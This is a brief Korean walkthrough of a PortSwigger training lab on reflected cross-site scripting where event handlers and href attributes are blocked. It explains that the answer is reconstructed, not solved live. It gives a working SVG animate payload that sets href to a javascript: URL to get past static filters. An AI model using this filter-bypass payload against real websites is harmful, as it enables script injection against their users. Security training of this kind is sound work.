# 이벤트 핸들러와 href 속성이 차단된 Reflected XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-event-handlers-and-href-attributes-blocked)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

이벤트 핸들러와 href 속성이 모두 차단됨. SVG animate로 href를 주입.

## 풀이

```
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click</text></a></svg>
```

사용자가 텍스트를 클릭하면 실행.

## 포인트

- `animate`로 나중에 href를 설정해 정적 필터를 우회.
